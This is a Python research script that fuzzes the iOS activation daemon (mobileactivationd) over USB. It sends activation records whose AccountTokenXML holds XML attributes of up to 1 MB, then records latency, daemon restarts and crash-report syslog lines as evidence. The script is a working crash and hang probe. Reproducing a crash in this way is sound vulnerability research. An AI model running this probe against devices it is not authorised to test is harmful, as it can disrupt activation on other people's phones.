"""Size ladder for the AccountTokenXML attribute that produced a 385 report.

Fresh session per size, then 3 s of syslog watch. Records latency, daemon pid
stability, and every ReportCrash/OSAnalytics line in the window.

Evidence: lab/snapshots/ma-hang-<stamp>.json
"""
from __future__ import annotations

import asyncio
import json
import pathlib
import re
import sys
import time

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import _common as C  # noqa: E402

NOTES = C.ROOT / "ios-activation-protocol-notes-main" / "ios-activation-protocol-notes-main" / "scripts"
sys.path.insert(0, str(NOTES / "lib"))
import activation as act  # noqa: E402

from pymobiledevice3.services.syslog import SyslogService  # noqa: E402

MARKERS = ("ReportCrash", "ReportCrashService", "Formulating", "Parsing corpse",
           "non-actionable", "Terminating", "watchdog", "Jetsam", "mobileactivationd")


def huge_attr(size: int) -> bytes:
    return (b'<?xml version="1.0"?><plist version="1.0"><dict><key>k</key><string a="'
            + b"A" * size + b'">v</string></dict></plist>')


async def amain() -> int:
    C.ensure_dirs()
    ld = await act.connect()
    serial = await ld.get_value(key="SerialNumber")
    key, cert = act.rsa_key_and_cert()
    stamp = C.stamp()
    lines: list[dict] = []
    stop = asyncio.Event()

    async def reader() -> None:
        try:
            async with SyslogService(ld) as svc:
                async for line in svc.watch():
                    text = str(line)
                    if any(m in text for m in MARKERS):
                        lines.append({"t": time.time(), "line": text[:1500]})
                    if stop.is_set():
                        break
        except Exception as exc:  # noqa: BLE001
            lines.append({"t": time.time(), "line": f"<syslog {type(exc).__name__}: {exc}>"})

    task = asyncio.create_task(reader())
    await asyncio.sleep(2.0)
    evidence: dict = {"started": C.now_iso(), "cases": []}
    pid_pat = re.compile(r"mobileactivationd(?:\([^)]*\))?\[(\d+)\]")
    try:
        for size in (4 * 1024, 64 * 1024, 256 * 1024, 512 * 1024, 1024 * 1024):
            session = await act.open_session(ld, post_activation=False)
            if session is None:
                evidence["cases"].append({"size": size, "error": "session"})
                continue
            record = act.build_record(ld.udid, serial, act.randomness_of(session),
                                      key=key, cert=cert)
            record["AccountTokenXML"] = huge_attr(size)
            mark = len(lines)
            t0 = time.monotonic()
            result = await act.send(ld, {"Command": "HandleActivationInfoRequest", "Value": record})
            elapsed = int((time.monotonic() - t0) * 1000)
            await asyncio.sleep(3.0)
            window = lines[mark:]
            pids = {pid for entry in window for pid in pid_pat.findall(entry["line"])}
            row = {
                "size": size, "ms": elapsed, "innermost": act.innermost(result),
                "pids": sorted(pids),
                "report_lines": [e["line"][:300] for e in window
                                 if any(k in e["line"] for k in
                                        ("ReportCrashService", "Formulating", "Parsing corpse",
                                         "non-actionable", "Terminating", "watchdog", "Jetsam"))],
            }
            evidence["cases"].append(row)
            print(f"size={size:>8} {elapsed:>5}ms {row['innermost'][:40]:<40} pids={sorted(pids)} reports={len(row['report_lines'])}")
            for line in row["report_lines"][:6]:
                print("    " + line[:200])
        evidence["state_after"] = {k: await ld.get_value(key=k) for k in ("ActivationState", "BrickState")}
    finally:
        stop.set()
        task.cancel()
        try:
            await task
        except asyncio.CancelledError:
            pass
        try:
            await ld.close()
        except Exception:  # noqa: BLE001
            pass
    out = C.SNAPSHOTS / f"ma-hang-{stamp}.json"
    out.write_text(json.dumps(evidence, indent=2, default=str), encoding="utf-8")
    print(f"[*] evidence: {out}")
    return 0


if __name__ == "__main__":
    C.setup_console()
    raise SystemExit(asyncio.run(amain()))
